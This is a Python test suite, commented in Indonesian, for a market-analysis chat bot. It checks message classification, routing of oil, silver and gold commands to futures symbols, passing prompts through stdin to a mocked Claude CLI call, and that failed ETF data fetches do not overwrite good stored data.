    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    i = src.index('elif kind == "narasi":')
    blok = src[i:i + 3500]
    for skrip in ("cloud/rotasi.py", "cloud/pasarglobal.py", "cloud/sentiment.py", "cloud/musim.py"):
        assert skrip in blok, skrip
    n = open(os.path.join(AKAR, "cloud", "prompts", "narasi.md"), encoding="utf-8").read()
    assert "JANGAN menarik ulang" in n and "JANGAN menjalankan\n`kategori.py --daftar` lagi" in n


# ------------------------- mode jawaban narasi: rencana posisi hanya kalau DIMINTA (1 Okt 2026)

def test_narasi_tanpa_permintaan_beli_tidak_memberi_rencana_posisi():
    """"narasi apa yang sedang hype" dulu tetap dijawab Entry/Invalid/Target per koin."""
    for t in ("narasi apa yang sedang hype", "kategori apa yang lagi menguat",
              "narasi apa yang lagi jalan"):
        assert bot.classify(t) == "narasi", t
        p = bot.build_narasi_prompt(t, "DATA")
        assert "MODE JAWABAN NARASI (ditetapkan kode): PETA" in p, t
        assert "LEWATI langkah 5–6" in p


def test_narasi_dengan_permintaan_beli_memberi_rencana_posisi():
    for t in ("carikan koin narasi AI yang layak dibeli", "rekomendasi koin narasi rwa",
              "narasi apa yang bagus buat akumulasi"):
        assert "MODE JAWABAN NARASI (ditetapkan kode): POSISI" in \
            bot.build_narasi_prompt(t, "DATA"), t


def test_narasi_md_tunduk_pada_mode_dari_kode():
    src = open(os.path.join(AKAR, "cloud", "prompts", "narasi.md"), encoding="utf-8").read()
    assert "Bentuk jawaban DITETAPKAN KODE" in src
    assert "Susunan WAJIB untuk MODE POSISI" in src


# ------------------------- istilah trading bahasa Inggris = pesan pasar (6 Okt 2026)

def test_istilah_struktur_pasar_bukan_obrolan_ringan():
    """Run 37248977364: "liquidation sweep" jatuh ke RINGAN (8 putaran) lalu habis untuk
    ToolSearch — balasannya ditandai audit "angka tanpa tanggal"."""
    for t in ("kalo ini cuma liquidation sweep gimana jadinya?",
              "ini stop hunt atau breakdown beneran?", "btc lagi sideways ya?"):
        assert bot.pesan_pasar(t), t
        assert bot.bobot_chat(t, True)[2] >= 20, t


def test_kata_umum_tidak_dianggap_istilah_trading():
    for t in ("long weekend enaknya kemana", "aku lagi short waktu nih", "makasih bos"):
        assert not bot.pesan_pasar(t), t


def test_petunjuk_mcp_hanya_saat_mcp_diberikan():
    """Lima ToolSearch berkata kunci menghabiskan jatah 8 putaran (run 37248977364)."""
    _perintah_untuk(tools_override=bot.TOOLS_WEB)
    masuk = _perintah_untuk.masuk
    assert masuk.endswith(bot.PETUNJUK_MCP) and "select:" in masuk
    _perintah_untuk(tools_override=bot.TOOLS_SOSIAL)
    assert "ToolSearch" not in _perintah_untuk.masuk
    _perintah_untuk(with_tools=False)
    assert _perintah_untuk.masuk == "x"


# ------------------------- prompt lewat stdin (22 Des 2026, run 51013460250)

BATAS_ARGUMEN_LINUX = 131072      # MAX_ARG_STRLEN: batas SATU argumen, bukan totalnya


def test_prompt_besar_tidak_pernah_jadi_argumen(monkeypatch):
    """Prompt sintesis BTC 133 ribu byte sebagai argumen -> OSError E2BIG, bot bisu."""
    tangkap = {}

    class _R:
        returncode, stdout, stderr = 0, "jawaban", ""

    def _run(cmd, **k):
        tangkap.update(cmd=cmd, masuk=k.get("input"))
        return _R()
    monkeypatch.setattr(bot.shutil, "which", lambda x: "/usr/bin/claude")
    monkeypatch.setattr(bot.subprocess, "run", _run)
    prompt = bot.build_synth_prompt("BTC", "é" * 60000)
    assert len(prompt.encode("utf-8")) > BATAS_ARGUMEN_LINUX, "fixture harus melewati batas"
    for kw in ({"with_tools": False}, {"tools_override": bot.TOOLS_WEB}, {}):
        bot.run_claude(prompt, 10, 5, model=bot.MODEL_SYNTH, **kw)
        assert tangkap["masuk"].startswith(prompt)
        assert max(len(a.encode("utf-8")) for a in tangkap["cmd"]) < 20000, kw


def test_claude_gagal_menyala_jadi_galat_biasa(monkeypatch, capsys):
    """OSError yang naik mematikan seluruh run; harus jadi (None, pesan) seperti galat lain."""
    def _run(cmd, **k):
        raise OSError(7, "Argument list too long", "/usr/bin/claude")
    monkeypatch.setattr(bot.shutil, "which", lambda x: "/usr/bin/claude")
    monkeypatch.setattr(bot.subprocess, "run", _run)
    keluar, err = bot.run_claude("x", 10, 5)
    assert keluar is None and err and "/usr/bin" not in err
    assert "errno=7" in capsys.readouterr().err


# ------------------------- konsistensi mode analisa vs ngobrol (15 Okt 2026)

def test_perintah_analisa_bentuk_sopan_tetap_mode_analisa():
    """"tolong analisa btc" dulu masuk NGOBROL, "analisa btc" masuk ANALISA — permintaan
    sama, jawaban beda bentuk & kedalaman."""
    for t, harus in [("tolong analisa btc", "analisa btc"), ("minta analisa sol dong", "analisa sol"),
                     ("coba analisa render", "analisa render"), ("analisain eth", "analisa eth"),
                     ("btc analisa dong", "analisa btc"), ("bisa tolong analisa pons?", "analisa pons")]:
        assert bot.classify(t) == "analisa", t
        assert bot.normal_perintah_analisa(t) == harus, t


def test_analisa_konten_bukan_koin():
    for t in ("coba analisa ini", "analisa chart ini", "analisa data ini",
              "menurutmu analisa ini bener ga"):
        assert bot.classify(t) == "chat", t


def test_kosakata_fundamental_membuka_pencarian_koin():
    """"bagaimana revenue dari pons?" dulu bukan pesan pasar -> PONS tidak dicari sama
    sekali, padahal "analisa pons" mengenalinya."""
    for t in ("bagaimana revenue dari pons?", "tokenomics hype gimana", "fee protokol uniswap naik?"):
        assert bot.pesan_pasar(t), t


def test_lanjutan_mewarisi_aset_bobot_dan_proyeksi():
    """Run 4 Okt: "bagaimana proyeksi kamu untuk btc ... sebulan" (SEDANG + proyeksi) lalu
    "kalo dalam jangka waktu seminggu?" dipilah RINGAN, tanpa aset, tanpa proyeksi."""
    import tempfile as _tf
    import time as _t
    asli = (bot.JEJAK_PATH, bot.simpan_riwayat, bot.send_message, bot.run_claude,
            bot.data_mentah_crypto, bot.data_proyeksi, bot._muat_riwayat)
    bot.JEJAK_PATH = os.path.join(_tf.mkdtemp(), "d.json")
    bot.simpan_riwayat = lambda *a: None
    bot.send_message = lambda *a: True
    dipanggil = {}
    bot.data_mentah_crypto = lambda s, *a, **k: (dipanggil.__setitem__("aset", s), "### DATA")[1]
    bot.data_proyeksi = lambda t, j, s: (dipanggil.__setitem__("proyeksi", (t, s)), "### PROYEKSI")[1]
    bot.run_claude = lambda p, *a, **k: (dipanggil.__setitem__("putaran", k.get("max_turns")),
                                         ("ok", None))[1]
    bot._muat_riwayat = lambda: [{
        "chat": bot._id_chat("9"), "waktu": _t.time() - 600, "waktu_utc": "x",
        "pesan": "bagaimana proyeksi kamu untuk btc dalam jangka waktu menengah untuk sebulan",
        "balasan": "BTC ...", "angka_kunci": []}]
    try:
        bot.process("tok", "9", "kalo dalam jangka waktu seminggu?")
        assert dipanggil.get("aset") == "BTC", dipanggil
        assert dipanggil.get("proyeksi", (None, None))[1] == "BTC", dipanggil
        assert dipanggil.get("putaran", 0) >= 20, dipanggil
        dipanggil.clear()
        bot.process("tok", "9", "makasih ya")
        assert "aset" not in dipanggil and dipanggil.get("putaran") == 8, dipanggil
    finally:
        (bot.JEJAK_PATH, bot.simpan_riwayat, bot.send_message, bot.run_claude,
         bot.data_mentah_crypto, bot.data_proyeksi, bot._muat_riwayat) = asli


def test_lanjutan_tanpa_riwayat_tidak_mengarang_aset():
    asli = bot._muat_riwayat
    bot._muat_riwayat = lambda: []
    try:
        assert bot.lanjutan_pasar("kalo dalam jangka waktu seminggu?", "9") is None
    finally:
        bot._muat_riwayat = asli


# ------------------------------------------- minyak WTI (CL=F) — bug routing 16 Okt 2026
# "analisa minyak" -> ('crypto', 'MINYAK') dan "analisa oil" -> ('crypto', 'OIL'): bot
# menganalisa koin yang tidak ada, padahal backtest.py sudah lama memetakan OIL -> CL=F.

@pytest.mark.parametrize("pesan,simbol", [
    ("analisa minyak", "CL=F"), ("analisa oil", "CL=F"), ("analisa wti", "CL=F"),
    ("analisa crude oil", "CL=F"), ("analisis minyak", "CL=F"),
    ("analisa perak", "SI=F"), ("analisa silver", "SI=F"),
    # penjaga regresi: emas TETAP kontrak COMEX, bukan saham Barrick
    ("analisa emas", "GC=F"), ("analisa gold", "GC=F"),
])
def test_perintah_analisa_komoditas(pesan, simbol):
    """Dari teks mentah, lewat jalur yang sama dengan process(): classify ->
    normal_perintah_analisa -> jenis_aset."""
    assert bot.classify(pesan) == "analisa"
    kata = bot.normal_perintah_analisa(pesan).strip().lower().split()
    assert bot.jenis_aset(" ".join(kata[1:])) == ("forex", simbol)


@pytest.mark.parametrize("pesan", [
    # "crude" kata sifat Inggris biasa; hanya perintah "analisa crude" yang dipetakan
    "this is a crude estimate",
    # minyak/oil yang BUKAN minyak mentah
    "minyak goreng naik lagi", "harga minyak sawit", "olive oil prices",
    # kata yang MEMUAT "oil" tanpa batas kata
    "the boiling point", "soil and toil", "oily chart",
])
def test_minyak_tidak_salah_tangkap(pesan):
    assert bot.aset_dari_pesan(pesan) == (None, None)
    assert "CL=F" not in bot._semua_aset(pesan)


@pytest.mark.parametrize("pesan,simbol", [
    # "snake oil" lazim di obrolan kripto. Kalau ikut dihitung CL=F, pesan ini terbaca
    # MULTI-ASET dan brief BTC batal dikumpulkan.
    ("koin ini snake oil, btc lebih aman", "BTC"),
    ("burning the midnight oil on sol", "SOL"),
])
def test_ungkapan_oil_tidak_membatalkan_brief_koin(pesan, simbol):
    assert bot.aset_dari_pesan(pesan) == ("crypto", simbol)


@pytest.mark.parametrize("pesan", ["oil vs btc", "emas vs minyak", "crude oil dan gold"])
def test_minyak_dalam_perbandingan_tetap_multi_aset(pesan):
    assert bot.aset_dari_pesan(pesan) == (None, None)
    assert "CL=F" in bot._semua_aset(pesan)


def test_minyak_disebut_sendiri_tanpa_judul_aset():
    """User yang mengetik "minyak" sudah menyebut asetnya — judul tidak perlu menyala;
    kalau menyala, namanya terbaca manusia, bukan kode Yahoo."""
    assert bot._disebut_di_pesan("minyak gimana", "CL=F")
    assert bot._disebut_di_pesan("oil gimana", "CL=F")
    assert not bot._disebut_di_pesan("minyak goreng gimana", "CL=F")
    assert bot._jenis_ticker("CL=F") == "forex"
    assert "minyak WTI" in bot.judul_aset("CL=F", "btc gimana", "9")


def test_analisa_minyak_sampai_ke_data_mentah_pasar():
    """Jalur process() SUNGGUHAN: "analisa minyak" harus memanggil data_mentah_pasar
    dengan CL=F, bukan data_mentah_crypto dengan koin "MINYAK"."""
    import tempfile as _tf
    asli = (bot.JEJAK_PATH, bot.simpan_riwayat, bot.send_message, bot.run_claude,
            bot.data_mentah_pasar, bot.data_mentah_crypto)
    bot.JEJAK_PATH = os.path.join(_tf.mkdtemp(), "d.json")
    bot.simpan_riwayat = lambda *a, **k: None
    pesan_keluar, dipanggil = [], {}
    bot.send_message = lambda tok, chat, teks, *a, **k: (pesan_keluar.append(teks), True)[1]
    bot.data_mentah_pasar = lambda s, j, *a, **k: (dipanggil.__setitem__("pasar", (s, j)),
                                                   "### DATA")[1]
    bot.data_mentah_crypto = lambda s, *a, **k: (dipanggil.__setitem__("crypto", s),
                                                 "### DATA")[1]
    bot.run_claude = lambda p, *a, **k: ("ok", None)
    try:
        for teks, simbol in [("analisa minyak", "CL=F"), ("analisa oil", "CL=F"),
                             ("analisa perak", "SI=F"), ("analisa emas", "GC=F")]:
            dipanggil.clear(); pesan_keluar.clear()
            bot.process("tok", "9", teks)
            assert dipanggil.get("pasar") == (simbol, "forex"), (teks, dipanggil)
            assert "crypto" not in dipanggil, (teks, dipanggil)
        assert any("riset komoditas emas" in p for p in pesan_keluar), pesan_keluar
    finally:
        (bot.JEJAK_PATH, bot.simpan_riwayat, bot.send_message, bot.run_claude,
         bot.data_mentah_pasar, bot.data_mentah_crypto) = asli


def test_kejutan_membuang_return_dari_harga_negatif(monkeypatch):
    """CL=F ditutup -37,63 pada 20 Apr 2020. Return persen dari harga <= 0 tak bermakna —
    reaksi CPI H+5 minyak sempat menampilkan "terburuk -267,92%"."""
    import market
    hari = 86400 * 1000
    t0 = 1586736000 * 1000          # 2020-04-13
    harga = [20, 19, 18, 10, -37.63, 10, 15, 17, 18, 19, 20, 21]
    candles = [[t0 + i * hari, h, h, h, h, 0] for i, h in enumerate(harga)]
    monkeypatch.setattr(market, "tarik", lambda *a, **k: (candles, {}, None))
    # 16 Apr: H+1 mendarat di candle negatif (dibuang), H+0 & H+5 sah.
    # 17 Apr: candle rilisnya sendiri negatif -> H+0, H+1, H+5 semua dibuang.
    riwayat = [{"tanggal_rilis": "2020-04-16", "kejutan_pp": 0.1},
               {"tanggal_rilis": "2020-04-17", "kejutan_pp": -0.1}]
    catatan, meta = _kejutan._per_rilis("CL=F", riwayat, True)
    assert [c["tanggal"] for c in catatan] == ["2020-04-16"]
    assert sorted(catatan[0]["ret"]) == [0, 5]
    assert meta["return_dibuang_harga_tidak_positif"] == 4, meta


# ------------------------------------- minyak: bingkai analisa sendiri, bukan bingkai emas

def test_gather_minyak_mencari_katalis_pasokan():
    """Prompt pencari berita untuk CL=F dulu hanya meminta data AS & dolar/yield —
    bingkai emas. Penggerak minyak (stok EIA, OPEC+) tidak pernah dicari."""
    p = bot.build_gather_pasar("CL=F", "forex")
    for kata in ("EIA", "OPEC+", "Cushing", "Baker Hughes"):
        assert kata in p, kata
    assert "ETF emas" not in p
    emas = bot.build_gather_pasar("GC=F", "forex")
    assert "ETF emas" in emas and "OPEC+" not in emas


def test_acuan_penggerak_hanya_untuk_komoditasnya(monkeypatch):
    """minyak_drivers.md menempel ke brief CL=F saja; gold_drivers.md ke emas saja.
    Script dijalankan palsu — yang diuji pemilihan acuannya, bukan jaringannya."""
    monkeypatch.setattr(bot, "_jalankan_terukur", lambda label, args: ("{}", None))
    monkeypatch.setattr(bot, "_sisipkan_jejak", lambda bagian: None)
    monkeypatch.setattr(bot, "_sisipkan_pantau", lambda bagian, teks: None)
    minyak = bot.data_mentah_pasar("CL=F", "forex", proyeksi=False)
    assert "[ACUAN PENGGERAK MINYAK]" in minyak
    assert "[ACUAN PENGGERAK EMAS]" not in minyak
    assert "GAGAL" not in minyak
    emas = bot.data_mentah_pasar("GC=F", "forex", proyeksi=False)
    assert "[ACUAN PENGGERAK EMAS]" in emas and "[ACUAN PENGGERAK MINYAK]" not in emas
    eur = bot.data_mentah_pasar("EURUSD", "forex", proyeksi=False)
    assert "[ACUAN PENGGERAK" not in eur


def test_arah_emas_tidak_disalin_ke_minyak():
    """makro.py memberi arah_emas_bila_naik. Untuk minyak arahnya bisa TERBALIK (data kuat
    = permintaan naik), jadi ketiga tempat yang dibaca model harus menyatakannya."""
    acuan = open(os.path.join(AKAR, "cloud", "data", "minyak_drivers.md"),
                 encoding="utf-8").read()
    pasar = open(os.path.join(AKAR, "cloud", "prompts", "analisa_pasar.md"),
                 encoding="utf-8").read()
    makro = open(os.path.join(AKAR, "cloud", "makro.py"), encoding="utf-8").read()
    for teks in (acuan, pasar):
        assert re.search(r"arah_emas_bila_naik.{0,40}TIDAK berlaku", teks, re.S), teks[:80]
    assert "arah_emas_bila_naik HANYA untuk emas/perak" in makro
    # Arah yang belum diuji harus berlabel begitu — jangan tampil seperti temuan.
    assert "BELUM diuji" in acuan and "BELUM diuji" in pasar
    assert "minyak_drivers.md" in pasar
    assert "komoditas: nama" in pasar          # header kartu punya varian komoditas
    # Bagian khusus minyak tinggal di acuan (hanya ikut brief CL=F), bukan di prompt yang
    # dibaca SETIAP analisa saham/forex/emas — jangan bayar token minyak di analisa NVDA.
    assert "OPEC+ terakhir & berikutnya" in acuan and "OPEC+ terakhir" not in pasar
    assert "**Minyak:**" not in pasar


def test_tarik_etf_gagal_tidak_menimpa_data_lama(tmp_path, monkeypatch):
    """15 Nov 2026: endpoint ETF SoSoValue 404 -> 5 rb baris data baik ditimpa pesan galat."""
    import sosovalue as sv
    jalur = tmp_path / "etf.json"
    baik = {"data": {"us-btc-spot/historis": {"data": [{"date": "2026-11-07", "x": 1}]}}}
    jalur.write_text(json.dumps(baik), encoding="utf-8")
    monkeypatch.setattr(sv, "ETF_PATH", str(jalur))
    monkeypatch.setattr(sv, "panggil", lambda *a, **k: (None, False, "HTTP 404"))
    sv.tarik_etf()
    isi = json.loads(jalur.read_text(encoding="utf-8"))
    assert isi["data"]["us-btc-spot/historis"] == baik["data"]["us-btc-spot/historis"]
    assert "HTTP 404" in isi["gagal_terakhir"]["us-btc-spot/historis"]
    assert "tidak_tersedia" in isi["data"]["us-eth-spot/historis"]   # tak ada data lama
